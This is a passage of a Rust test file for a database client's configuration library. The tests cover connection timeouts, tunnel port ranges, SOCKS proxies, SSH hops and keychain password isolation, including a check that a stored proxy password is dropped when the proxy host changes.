    assert_eq!(resolve(&fx), LocalPort::Fixed(15432));
    let config = load(Some(&fx.repo()), &fx.user());
    assert_eq!(
        ConnectionDraft::from_entry(config.connection(&id).unwrap()).local_port,
        Some(15432)
    );
    // Without a tunnel, the form leaves it out.
    let direct = ConnectionDraft {
        tunnel: String::new(),
        ..draft.clone()
    };
    assert_eq!(direct.to_file(&config).unwrap().local_port, None);
    let cleared = ConnectionDraft {
        local_port: None,
        ..draft
    };
    spelaion_config::update_connection(&config, &id, &cleared, None, &backend).unwrap();
    assert!(
        !std::fs::read_to_string(&path)
            .unwrap()
            .contains("local_port")
    );

    // Hand-written mistakes are reported, not guessed at.
    for (file, content, expected) in [
        (
            "direct.toml",
            "schema_version = 1\nengine = \"postgres\"\nhost = \"h\"\ndatabase = \"d\"\nuser = \"u\"\nlocal_port = 5433\n",
            "needs a tunnel",
        ),
        (
            "zero.toml",
            "schema_version = 1\nengine = \"postgres\"\nhost = \"h\"\ndatabase = \"d\"\nuser = \"u\"\ntunnel = \"bastion\"\nlocal_port = 0\n",
            "from 1 to 65535",
        ),
        (
            "remote.toml",
            "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"/srv/app.db\"\ntunnel = \"bastion\"\nlocal_port = 5433\n",
            "needs a tunnel",
        ),
    ] {
        let written = fx.write(&format!("repo/.spelaion/connections/{file}"), content);
        let config = load(Some(&fx.repo()), &fx.user());
        assert!(
            config
                .problems
                .iter()
                .any(|p| p.file.ends_with(file) && p.message.contains(expected)),
            "{file}: {:?}",
            config.problems
        );
        std::fs::remove_file(written).unwrap();
    }

    // A wrong personal range is reported and tunnels take any free port.
    for range in [
        "port_min = 30000\nport_max = 20000\n",
        "port_min = 30000\n",
        "port_min = 0\nport_max = 10\n",
    ] {
        fx.write(
            "user/user.toml",
            &format!("[vars]\ndb_user = \"ana\"\n\n[tunnels]\n{range}"),
        );
        let config = load(Some(&fx.repo()), &fx.user());
        assert!(
            config
                .problems
                .iter()
                .any(|p| p.message.contains("[tunnels]")),
            "{range}: {:?}",
            config.problems
        );
        assert_eq!(config.user.tunnels, Default::default());
        assert_eq!(config.user.vars["db_user"], "ana");
    }
}

#[test]
fn session_keepalives_are_written_resolved_and_refused_for_files() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("session-keepalive");
    let path = fx.write("repo/.spelaion/connections/prod/orders.toml", ORDERS);
    fx.write("repo/.spelaion/tunnels/bastion.toml", BASTION);
    fx.write("user/user.toml", "[vars]\ndb_user = \"ana\"\n");
    let backend = FakeBackend {
        env: BTreeMap::from([("REGION".into(), "eu".into())]),
        ..Default::default()
    };
    let id = ws("prod/orders");
    let resolve = |fx: &Fixture| {
        let config = load(Some(&fx.repo()), &fx.user());
        assert!(config.problems.is_empty(), "{:?}", config.problems);
        Resolver::new(&config, &fx.trusted(), &backend)
            .resolve(&ws("prod/orders"))
            .unwrap()
            .keepalive
    };
    assert_eq!(resolve(&fx), None);

    let config = load(Some(&fx.repo()), &fx.user());
    let draft = ConnectionDraft {
        keepalive: Some(300),
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    spelaion_config::update_connection(&config, &id, &draft, None, &backend).unwrap();
    assert!(
        std::fs::read_to_string(&path)
            .unwrap()
            .contains("keepalive = 300")
    );
    assert_eq!(resolve(&fx), Some(std::time::Duration::from_secs(300)));
    // 0 turns it off and leaves the file.
    let config = load(Some(&fx.repo()), &fx.user());
    let off = ConnectionDraft {
        keepalive: Some(0),
        ..draft
    };
    spelaion_config::update_connection(&config, &id, &off, None, &backend).unwrap();
    assert!(
        !std::fs::read_to_string(&path)
            .unwrap()
            .contains("keepalive")
    );
    assert_eq!(resolve(&fx), None);

    for (file, content, expected) in [
        (
            "file.toml",
            "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"app.db\"\nkeepalive = 60\n",
            "database servers",
        ),
        (
            "long.toml",
            "schema_version = 1\nengine = \"postgres\"\nhost = \"h\"\ndatabase = \"d\"\nuser = \"u\"\nkeepalive = 100000\n",
            "at most",
        ),
    ] {
        let written = fx.write(&format!("repo/.spelaion/connections/{file}"), content);
        let config = load(Some(&fx.repo()), &fx.user());
        assert!(
            config
                .problems
                .iter()
                .any(|p| p.file.ends_with(file) && p.message.contains(expected)),
            "{file}: {:?}",
            config.problems
        );
        std::fs::remove_file(written).unwrap();
    }
}

/// A connection's own connect timeout (ADR-032): written by the form, resolved into the
/// driver's parameters, refused for local files and out of range.
#[test]
fn connect_timeouts_are_written_resolved_and_validated() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("connect-timeout");
    let path = fx.write("repo/.spelaion/connections/prod/orders.toml", ORDERS);
    fx.write("repo/.spelaion/tunnels/bastion.toml", BASTION);
    fx.write("user/user.toml", "[vars]\ndb_user = \"ana\"\n");
    let backend = FakeBackend {
        env: BTreeMap::from([("REGION".into(), "eu".into())]),
        ..Default::default()
    };
    let id = ws("prod/orders");
    let resolve = |fx: &Fixture| {
        let config = load(Some(&fx.repo()), &fx.user());
        assert!(config.problems.is_empty(), "{:?}", config.problems);
        Resolver::new(&config, &fx.trusted(), &backend)
            .resolve(&ws("prod/orders"))
            .unwrap()
            .params
    };
    let params = resolve(&fx);
    assert_eq!(params.connect_timeout, None);
    assert_eq!(params.connect_timeout(), std::time::Duration::from_secs(15));

    let config = load(Some(&fx.repo()), &fx.user());
    let draft = ConnectionDraft {
        connect_timeout: Some(40),
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    spelaion_config::update_connection(&config, &id, &draft, None, &backend).unwrap();
    assert!(
        std::fs::read_to_string(&path)
            .unwrap()
            .contains("connect_timeout = 40")
    );
    assert_eq!(
        resolve(&fx).connect_timeout(),
        std::time::Duration::from_secs(40)
    );
    // Emptied in the form: back to the default, and out of the file.
    let config = load(Some(&fx.repo()), &fx.user());
    let cleared = ConnectionDraft {
        connect_timeout: None,
        statement_timeout: None,
        ..draft
    };
    spelaion_config::update_connection(&config, &id, &cleared, None, &backend).unwrap();
    assert!(
        !std::fs::read_to_string(&path)
            .unwrap()
            .contains("connect_timeout")
    );

    for (file, content, expected) in [
        (
            "file.toml",
            "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"app.db\"\nconnect_timeout = 5\n",
            "database servers",
        ),
        (
            "zero.toml",
            "schema_version = 1\nengine = \"postgres\"\nhost = \"h\"\ndatabase = \"d\"\nuser = \"u\"\nconnect_timeout = 0\n",
            "from 1 to 600",
        ),
        (
            "long.toml",
            "schema_version = 1\nengine = \"postgres\"\nhost = \"h\"\ndatabase = \"d\"\nuser = \"u\"\nconnect_timeout = 601\n",
            "from 1 to 600",
        ),
    ] {
        let written = fx.write(&format!("repo/.spelaion/connections/{file}"), content);
        let config = load(Some(&fx.repo()), &fx.user());
        assert!(
            config
                .problems
                .iter()
                .any(|p| p.file.ends_with(file) && p.message.contains(expected)),
            "{file}: {:?}",
            config.problems
        );
        std::fs::remove_file(written).unwrap();
    }
}

#[test]
fn statement_timeouts_are_written_resolved_and_validated() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("statement-timeout");
    let path = fx.write("repo/.spelaion/connections/prod/orders.toml", ORDERS);
    fx.write("repo/.spelaion/tunnels/bastion.toml", BASTION);
    fx.write(
        "user/user.toml",
        "[vars]
db_user = \"ana\"
",
    );
    let backend = FakeBackend {
        env: BTreeMap::from([("REGION".into(), "eu".into())]),
        ..Default::default()
    };
    let id = ws("prod/orders");
    let resolve = |fx: &Fixture| {
        let config = load(Some(&fx.repo()), &fx.user());
        assert!(config.problems.is_empty(), "{:?}", config.problems);
        Resolver::new(&config, &fx.trusted(), &backend)
            .resolve(&ws("prod/orders"))
            .unwrap()
            .statement_timeout
    };
    assert_eq!(resolve(&fx), None, "no limit by default");

    let config = load(Some(&fx.repo()), &fx.user());
    let draft = ConnectionDraft {
        statement_timeout: Some(90),
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    spelaion_config::update_connection(&config, &id, &draft, None, &backend).unwrap();
    assert!(
        std::fs::read_to_string(&path)
            .unwrap()
            .contains("statement_timeout = 90")
    );
    assert_eq!(resolve(&fx), Some(std::time::Duration::from_secs(90)));
    // 0 means no limit, and leaves the file.
    let config = load(Some(&fx.repo()), &fx.user());
    let off = ConnectionDraft {
        statement_timeout: Some(0),
        ..draft
    };
    spelaion_config::update_connection(&config, &id, &off, None, &backend).unwrap();
    assert!(
        !std::fs::read_to_string(&path)
            .unwrap()
            .contains("statement_timeout")
    );
    assert_eq!(resolve(&fx), None);

    // Files have statements too; more than a day is refused.
    let file = fx.write(
        "repo/.spelaion/connections/file.toml",
        "schema_version = 1
engine = \"sqlite\"
database = \"app.db\"
statement_timeout = 5
",
    );
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    std::fs::remove_file(file).unwrap();
    fx.write(
        "repo/.spelaion/connections/long.toml",
        "schema_version = 1
engine = \"postgres\"
host = \"h\"
database = \"d\"
user = \"u\"
statement_timeout = 86401
",
    );
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(
        config
            .problems
            .iter()
            .any(|p| p.file.ends_with("long.toml") && p.message.contains("at most 86400")),
        "{:?}",
        config.problems
    );
}

#[test]
fn the_personal_port_range_is_saved_next_to_the_variables() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("port-range");
    let path = fx.write("user/user.toml", "# mine\n[vars]\ndb_user = \"ana\"\n");
    spelaion_config::set_tunnel_ports(&fx.user(), Some((20000, 20100))).unwrap();
    let config = load(None, &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    assert_eq!(config.user.tunnels.range(), Ok(Some((20000, 20100))));
    assert_eq!(config.user.vars["db_user"], "ana");
    assert!(
        std::fs::read_to_string(&path)
            .unwrap()
            .starts_with("# mine")
    );
    // A wrong range never reaches the file.
    let before = std::fs::read_to_string(&path).unwrap();
    assert!(spelaion_config::set_tunnel_ports(&fx.user(), Some((300, 200))).is_err());
    assert!(spelaion_config::set_tunnel_ports(&fx.user(), Some((0, 200))).is_err());
    assert_eq!(std::fs::read_to_string(&path).unwrap(), before);
    spelaion_config::set_tunnel_ports(&fx.user(), None).unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(!content.contains("tunnels"), "{content}");
    assert!(content.contains("db_user = \"ana\""), "{content}");
}

fn proxy_draft(host: &str) -> ProxyDraft {
    ProxyDraft {
        kind: ProxyType::Socks5,
        host: host.into(),
        port: Some(1080),
        user: "ana".into(),
        password: PasswordChoice::Keychain,
    }
}

#[test]
fn proxies_are_written_without_their_password_and_resolved() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("tunnel-proxy");
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();
    // A proxy alone: no hops.
    let draft = TunnelDraft {
        before: None,
        source: Source::User,
        name: "Corp proxy".into(),
        hops: Vec::new(),
        options: TunnelDraftOptions::default(),
        proxy: Some(proxy_draft("proxy.corp.example")),
        kubernetes: None,
        ssm: None,
    };
    let passwords = TunnelPasswords {
        hops: Vec::new(),
        proxy: Some(Secret::new("proxy-secret")),
    };
    let name = add_tunnel(&config, &draft, &passwords, &backend).unwrap();
    let path = fx.user().join("tunnels").join(format!("{name}.toml"));
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(content.contains("[proxy]"), "{content}");
    assert!(content.contains("type = \"socks5\""), "{content}");
    assert!(content.contains("secret = \"keychain\""), "{content}");
    assert!(!content.contains("proxy-secret"), "{content}");
    assert!(!content.contains("[[hops]]"), "{content}");
    let account = spelaion_config::proxy_account(&config, Source::User, &name);
    assert_eq!(
        backend
            .keychain
            .lock()
            .unwrap()
            .get(&account)
            .map(String::as_str),
        Some("proxy-secret")
    );

    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    let entry = config.tunnel_for(Source::User, &name).unwrap();
    assert_eq!(TunnelDraft::from_entry(entry).proxy, draft.proxy);
    let resolved = Resolver::new(&config, &fx.trusted(), &backend)
        .resolve_tunnel_draft(&TunnelDraft::from_entry(entry))
        .unwrap();
    let proxy = resolved.proxy.expect("a proxy");
    assert_eq!(
        (proxy.host.as_str(), proxy.port, proxy.user.as_deref()),
        ("proxy.corp.example", 1080, Some("ana"))
    );
    assert_eq!(proxy.password, Password::Value(Secret::new("proxy-secret")));

    // The same proxy with a hop behind it keeps the password…
    let mut with_hop = TunnelDraft::from_entry(entry);
    with_hop.hops = vec![hop(
        "bastion",
        "ana",
        vec![SshAuth::Agent],
        PasswordChoice::None,
    )];
    update_tunnel(
        &config,
        Source::User,
        &name,
        &with_hop,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    assert!(backend.keychain.lock().unwrap().contains_key(&account));
    // …but pointing it elsewhere forgets it: it is never sent to another proxy.
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.tunnel_for(Source::User, &name).unwrap();
    let mut moved = TunnelDraft::from_entry(entry);
    moved.proxy = Some(proxy_draft("evil.example"));
    update_tunnel(
        &config,
        Source::User,
        &name,
        &moved,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    assert!(!backend.keychain.lock().unwrap().contains_key(&account));
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(content.contains("host = \"evil.example\""), "{content}");

    // Removing the proxy keeps the hops; deleting the tunnel forgets a stored password.
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.tunnel_for(Source::User, &name).unwrap();
    let passwords = TunnelPasswords {
        hops: Vec::new(),
        proxy: Some(Secret::new("again")),
    };
    update_tunnel(
        &config,
        Source::User,
        &name,
        &TunnelDraft::from_entry(entry),
        &passwords,
        &backend,
    )
    .unwrap();
    assert!(backend.keychain.lock().unwrap().contains_key(&account));
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.tunnel_for(Source::User, &name).unwrap();
    let mut without = TunnelDraft::from_entry(entry);
    without.proxy = None;
    update_tunnel(
        &config,
        Source::User,
        &name,
        &without,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    assert!(!std::fs::read_to_string(&path).unwrap().contains("proxy"));
    assert!(!backend.keychain.lock().unwrap().contains_key(&account));
}

/// SOCKS4 (shared with SpelaionSSH's profiles): the user is its user id and there is no
/// password, so one given for it is refused, in a file and in the form.
#[test]
fn socks4_proxies_load_without_a_password_and_refuse_one() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("tunnel-socks4");
    fx.write(
        "user/tunnels/socks4.toml",
        "schema_version = 1\n[proxy]\ntype = \"socks4\"\nhost = \"proxy.corp\"\nport = 1080\nuser = \"ops\"\n",
    );
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    let backend = FakeBackend::default();
    let entry = config.tunnel_for(Source::User, "socks4").unwrap();
    let draft = TunnelDraft::from_entry(entry);
    assert_eq!(draft.proxy.as_ref().unwrap().kind, ProxyType::Socks4);
    let resolved = Resolver::new(&config, &fx.trusted(), &backend)
        .resolve_tunnel_draft(&draft)
        .unwrap();
    let proxy = resolved.proxy.expect("a proxy");
    assert_eq!(proxy.kind, ProxyType::Socks4);
    assert_eq!(proxy.user.as_deref(), Some("ops"));
    assert!(matches!(proxy.password, Password::None), "nothing to ask");

    // A password in the file: the file does not load, and says why.
    fx.write(
        "user/tunnels/socks4.toml",
        "schema_version = 1\n[proxy]\ntype = \"socks4\"\nhost = \"proxy.corp\"\nport = 1080\nuser = \"ops\"\npassword = { secret = \"keychain\" }\n",
    );
    let problems = load(Some(&fx.repo()), &fx.user()).problems;
    assert_eq!(problems.len(), 1, "{problems:?}");
    assert!(
        format!("{problems:?}").contains("SOCKS4 proxy has no password"),
        "{problems:?}"
    );
    std::fs::remove_file(fx.user().join("tunnels/socks4.toml")).unwrap();

    // From the form: written as `socks4` without a password, and refused with one, before
    // anything is stored.
    let config = load(Some(&fx.repo()), &fx.user());
    let mut proxy = proxy_draft("proxy.corp");
    proxy.kind = ProxyType::Socks4;
    proxy.password = PasswordChoice::None;
    let mut draft = TunnelDraft {
        before: None,
        source: Source::User,
        name: "Socks four".into(),
        hops: Vec::new(),
        options: TunnelDraftOptions::default(),
        proxy: Some(proxy),
        kubernetes: None,
        ssm: None,
    };
    let name = add_tunnel(&config, &draft, &TunnelPasswords::default(), &backend).unwrap();
    let content =
        std::fs::read_to_string(fx.user().join("tunnels").join(format!("{name}.toml"))).unwrap();
    assert!(content.contains("type = \"socks4\""), "{content}");
    assert!(!content.contains("password"), "{content}");

    draft.name = "Socks four with password".into();
    draft.proxy.as_mut().unwrap().password = PasswordChoice::Keychain;
    let passwords = TunnelPasswords {
        hops: Vec::new(),
        proxy: Some(Secret::new("never-stored")),
    };
    let error = add_tunnel(&config, &draft, &passwords, &backend).unwrap_err();
    assert!(error.to_string().contains("SOCKS4"), "{error}");
    assert!(backend.keychain.lock().unwrap().is_empty());
}

#[test]
fn invalid_proxies_explain_what_is_wrong() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("tunnel-proxy-invalid");
    let config = load(Some(&fx.repo()), &fx.user());
    let error = |draft: TunnelDraft| draft.to_file(&config).unwrap_err().message;
    let alone = |proxy: Option<ProxyDraft>| TunnelDraft {
        before: None,
        source: Source::User,
        name: "p".into(),
        hops: Vec::new(),
        options: TunnelDraftOptions::default(),
        proxy,
        kubernetes: None,
        ssm: None,
    };
    assert!(error(alone(None)).contains("[proxy]"));
    assert!(error(alone(Some(proxy_draft(" ")))).contains("host"));
    let mut no_port = proxy_draft("p");
    no_port.port = None;
    assert!(error(alone(Some(no_port))).contains("port"));
    for (file, content, expected) in [
        (
            "password.toml",
            "schema_version = 1\n\n[proxy]\ntype = \"http\"\nhost = \"p\"\nport = 3128\npassword = { secret = \"keychain\" }\n",
            "goes with a user",
        ),
        (
            "command.toml",
            "schema_version = 1\n\n[proxy]\ntype = \"socks5\"\nhost = \"p\"\nport = 1080\n\n[[hops]]\nhost = \"h\"\nuser = \"u\"\ncommand = \"ssh -W %h:%p jump\"\n",
            "cannot go through the proxy",
        ),
        (
            "kind.toml",
            "schema_version = 1\n\n[proxy]\ntype = \"https\"\nhost = \"p\"\nport = 1080\n",
            "https",
        ),
        (
            "socks4.toml",
            "schema_version = 1\n\n[proxy]\ntype = \"socks4\"\nhost = \"p\"\nport = 1080\nuser = \"u\"\npassword = { secret = \"prompt\" }\n",
            "SOCKS4 proxy has no password",
        ),
    ] {
        fx.write(&format!("user/tunnels/{file}"), content);
        let config = load(Some(&fx.repo()), &fx.user());
        assert!(
            config
                .problems
                .iter()
                .any(|p| p.file.ends_with(file) && p.message.contains(expected)),
            "{file}: {:?}",
            config.problems
        );
    }
}

#[test]
fn tunnels_in_use_cannot_be_deleted() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("tunnel-delete");
    let path = fx.write("repo/.spelaion/tunnels/prod.toml", HAND_WRITTEN_TUNNEL);
    fx.write(
        "repo/.spelaion/connections/orders.toml",
        "schema_version = 1\nname = \"Orders\"\nengine = \"postgres\"\nhost = \"h\"\ndatabase = \"d\"\nuser = \"u\"\ntunnel = \"prod\"\n",
    );
    let backend = FakeBackend::default();
    backend
        .keychain_set(&repo_hop(&fx, "prod", 1), "old")
        .unwrap();
    // A personal tunnel of the same name is not the one the repository connection uses.
    fx.write("user/tunnels/prod.toml", HAND_WRITTEN_TUNNEL);
    let config = load(Some(&fx.repo()), &fx.user());
    assert_eq!(
        spelaion_config::tunnel_users(&config, Source::Workspace, "prod"),
        vec!["Orders".to_string()]
    );
    assert!(spelaion_config::tunnel_users(&config, Source::User, "prod").is_empty());
    let err = delete_tunnel(&config, Source::Workspace, "prod", &backend).unwrap_err();
    assert!(err.to_string().contains("Orders"), "{err}");
    assert!(path.exists());

    std::fs::remove_file(fx.repo().join(".spelaion/connections/orders.toml")).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    delete_tunnel(&config, Source::Workspace, "prod", &backend).unwrap();
    assert!(!path.exists());
    assert!(
        !backend
            .keychain
            .lock()
            .unwrap()
            .contains_key(&repo_hop(&fx, "prod", 1))
    );
}

#[test]
fn shared_key_paths_work_on_every_machine() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("tunnel-paths");
    let config = load(Some(&fx.repo()), &fx.user());
    let home =
        PathBuf::from(std::env::var(if cfg!(windows) { "USERPROFILE" } else { "HOME" }).unwrap());
    let mut draft = two_hop_tunnel();
    draft.hops[0].auth = vec![SshAuth::Key];
    draft.hops[0].identity_file = home.join(".ssh").join("id_ed25519").display().to_string();
    draft.hops[1].auth = vec![SshAuth::Key];
    draft.hops[1].identity_file = fx.repo().join("keys").join("deploy").display().to_string();
    let file = draft.to_file(&config).unwrap();
    assert_eq!(
        file.hops[0].identity_file.as_deref(),
        Some("~/.ssh/id_ed25519")
    );
    assert_eq!(file.hops[1].identity_file.as_deref(), Some("keys/deploy"));
    // Personal tunnels never leave this computer: paths are kept as typed.
    let personal = TunnelDraft {
        source: Source::User,
        ..draft.clone()
    };
    assert_eq!(
        personal.to_file(&config).unwrap().hops[0].identity_file,
        Some(draft.hops[0].identity_file.clone())
    );
}

const KEYED_TUNNEL: &str = r#"
schema_version = 1

[[hops]]
host = "jump.example.com"
user = "deploy"
auth = ["key"]
identity_file = "../keys/id_ed25519"
"#;

/// Postgres through `tunnel`, with a relative CA certificate.
fn through(tunnel: &str) -> String {
    format!(
        "schema_version = 1\nengine = \"postgres\"\nhost = \"db.internal\"\ndatabase = \"app\"\n\
         user = \"app\"\ntunnel = \"{tunnel}\"\n\n[tls]\nmode = \"verify-full\"\nca = \"certs/ca.pem\"\n"
    )
}

/// A connection may use a tunnel from the other layer (`Config::tunnel_for`): the tunnel's
/// relative paths stay relative to its own folder, the connection's to the connection's.
#[test]
fn tunnel_paths_are_relative_to_the_tunnels_layer() {
    let _turn = crate::serial::file_turn(module_path!());
    // A personal connection through a repository tunnel.
    let fx = Fixture::new("cross-layer-repo-tunnel");
    fx.write("repo/.spelaion/tunnels/shared.toml", KEYED_TUNNEL);
    fx.write("user/connections/mine.toml", &through("shared"));
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    let id = ConnectionId {
        source: Source::User,
        path: "mine".into(),
    };
    let backend = FakeBackend::default();
    // The repository's tunnel still needs the repository trusted.
    let untrusted = TrustStore::load(&fx.user()).unwrap();
    assert!(matches!(
        Resolver::new(&config, &untrusted, &backend).resolve(&id),
        Err(ResolveError::Untrusted { .. })
    ));
    let trust = fx.trusted();
    let r = Resolver::new(&config, &trust, &backend)
        .resolve(&id)
        .unwrap();
    assert_eq!(
        r.tunnel.unwrap().hops[0].identity_file.as_deref(),
        Some(fx.repo().join("../keys/id_ed25519").as_path())
    );
    assert_eq!(
        r.params.ca_certificate.as_deref(),
        Some(fx.user().join("certs/ca.pem").as_path())
    );

    // A repository connection through a personal tunnel (the repository has none of that name).
    let fx = Fixture::new("cross-layer-user-tunnel");
    fx.write("user/tunnels/mine.toml", KEYED_TUNNEL);
    fx.write("repo/.spelaion/connections/app.toml", &through("mine"));
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    let trust = fx.trusted();
    let r = Resolver::new(&config, &trust, &backend)
        .resolve(&ws("app"))
        .unwrap();
    assert_eq!(
        r.tunnel.unwrap().hops[0].identity_file.as_deref(),
        Some(fx.user().join("../keys/id_ed25519").as_path())
    );
    assert_eq!(
        r.params.ca_certificate.as_deref(),
        Some(fx.repo().join("certs/ca.pem").as_path())
    );
}

/// An `identity_file` left empty, or whose variable is, names no key, as the editor's empty
/// field: it is not the folder it would be relative to.
#[test]
fn an_empty_key_file_names_none() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("empty-key-file");
    fx.write("user/user.toml", "[vars]\nno_key = \"\"\n");
    fx.write("repo/.spelaion/connections/app.toml", &through("bastion"));
    let backend = FakeBackend::default();
    for empty in ["", " ", "${user.no_key}"] {
        fx.write(
            "repo/.spelaion/tunnels/bastion.toml",
            &KEYED_TUNNEL.replace("../keys/id_ed25519", empty),
        );
        let config = load(Some(&fx.repo()), &fx.user());
        assert!(config.problems.is_empty(), "{:?}", config.problems);
        let trust = fx.trusted();
        let r = Resolver::new(&config, &trust, &backend)
            .resolve(&ws("app"))
            .unwrap();
        assert_eq!(r.tunnel.unwrap().hops[0].identity_file, None, "{empty:?}");
    }
}

/// Two projects with a connection of the same name used to share its keychain entry, so the
/// password of one project's server could be sent to the other's. Now each repository has
/// its own entries, named after its path (which its files cannot choose).
#[test]
fn projects_never_share_keychain_passwords() {
    let _turn = crate::serial::file_turn(module_path!());
    let first = Fixture::new("keychain-project-a");
    let second = Fixture::new("keychain-project-b");
    let backend = FakeBackend::default();
    let draft = ConnectionDraft {
        folder: "prod".into(),
        name: "orders".into(),
        ..postgres_draft()
    };
    let first_config = load(Some(&first.repo()), &first.user());
    add_connection(
        &first_config,
        &draft,
        Some(&Secret::new("first-project")),
        &backend,
    )
    .unwrap();
    let second_config = load(Some(&second.repo()), &second.user());
    add_connection(&second_config, &draft, None, &backend).unwrap();

    let id = ws("prod/orders");
    let first_config = load(Some(&first.repo()), &first.user());
    let second_config = load(Some(&second.repo()), &second.user());
    assert_ne!(
        connection_account(&first_config, &id),
        connection_account(&second_config, &id)
    );
    let resolved = Resolver::new(&second_config, &second.trusted(), &backend)
        .resolve(&id)
        .unwrap();
    assert_eq!(
        resolved.password,
        Password::Prompt {
            save_to: Some(connection_account(&second_config, &id))
        },
        "the other project's password must not be used"
    );
    let resolved = Resolver::new(&first_config, &first.trusted(), &backend)
        .resolve(&id)
        .unwrap();
    assert_eq!(
        resolved.password,
        Password::Value(Secret::new("first-project"))
    );
}

#[test]
fn personal_and_repository_entries_are_separate() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("keychain-layers");
    let config = load(Some(&fx.repo()), &fx.user());
    // Personal connections keep the names they always had.
    let personal = ConnectionId {
        source: Source::User,
        path: "scratch".into(),
    };
    assert_eq!(connection_account(&config, &personal), "~/scratch/password");
    assert!(connection_account(&config, &ws("scratch")).starts_with("repo:"));
    // A personal tunnel and a repository tunnel with the same name never share a password.
    assert_ne!(
        tunnel_account(&config, Source::User, "bastion", 0),
        tunnel_account(&config, Source::Workspace, "bastion", 0)
    );
    let backend = FakeBackend::default();
    let tunnel = |source| TunnelDraft {
        source,
        ..two_hop_tunnel()
    };
    add_tunnel(
        &config,
        &tunnel(Source::User),
        &vec![None, Some(Secret::new("personal"))].into(),
        &backend,
    )
    .unwrap();
    add_tunnel(
        &config,
        &tunnel(Source::Workspace),
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let resolved = Resolver::new(&config, &fx.trusted(), &backend)
        .resolve_tunnel_draft(&tunnel(Source::Workspace))
        .unwrap();
    assert!(matches!(resolved.hops[1].password, Password::Prompt { .. }));
    let resolved = Resolver::new(&config, &fx.trusted(), &backend)
        .resolve_tunnel_draft(&tunnel(Source::User))
        .unwrap();
    assert_eq!(
        resolved.hops[1].password,
        Password::Value(Secret::new("personal"))
    );
}

/// SQLite with a tunnel is a file on the server (ADR-018): its path is the server's, kept as
/// written. DuckDB may not have a tunnel, and `sqlite3` only goes with one.
#[test]
fn sqlite_files_on_a_server_go_through_a_tunnel() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("conn-sqlite-remote");
    std::fs::create_dir_all(fx.repo().join(".spelaion/connections")).unwrap();
    std::fs::create_dir_all(fx.repo().join(".spelaion/tunnels")).unwrap();
    std::fs::write(
        fx.repo().join(".spelaion/tunnels/jump.toml"),
        "schema_version = 1\n[[hops]]\nhost = \"files.internal\"\nuser = \"deploy\"\nauth = [\"agent\"]\n",
    )
    .unwrap();
    std::fs::write(
        fx.repo().join(".spelaion/connections/remote.toml"),
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"data/app.db\"\ntunnel = \"jump\"\nsqlite3 = \"/opt/sqlite/bin/sqlite3\"\n",
    )
    .unwrap();
    std::fs::write(
        fx.repo().join(".spelaion/connections/duck.toml"),
        "schema_version = 1\nengine = \"duckdb\"\ndatabase = \"x.duckdb\"\ntunnel = \"jump\"\n",
    )
    .unwrap();
    std::fs::write(
        fx.repo().join(".spelaion/connections/local.toml"),
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"x.db\"\nsqlite3 = \"sqlite3\"\n",
    )
    .unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let problems = format!("{:?}", config.problems);
    assert!(problems.contains("DuckDB is a local file"), "{problems}");
    assert!(problems.contains("sqlite3 only applies"), "{problems}");
    assert!(!problems.contains("remote.toml"), "{problems}");

    let backend = FakeBackend::default();
    let id = ConnectionId {
        source: Source::Workspace,
        path: "remote".into(),
    };
    let resolved = Resolver::new(&config, &fx.trusted(), &backend)
        .resolve(&id)
        .unwrap();
    // Not resolved against the repository: it is a path on the server.
    assert_eq!(resolved.params.database, "data/app.db");
    assert_eq!(resolved.sqlite3.as_deref(), Some("/opt/sqlite/bin/sqlite3"));
    assert_eq!(resolved.tunnel.unwrap().hops[0].host, "files.internal");
}

const PINNED_DB: &str = "schema_version = 1\nname = \"Orders\"\nengine = \"postgres\"\nhost = \"db.internal\"\ndatabase = \"orders\"\nuser = \"app\"\npassword = { secret = \"keychain\" }\ntunnel = \"bastion\"\n";
const PINNED_TUNNEL: &str = "schema_version = 1\n\n[[hops]]\nhost = \"bastion.internal\"\nuser = \"ops\"\nauth = [\"agent\"]\n";

#[test]
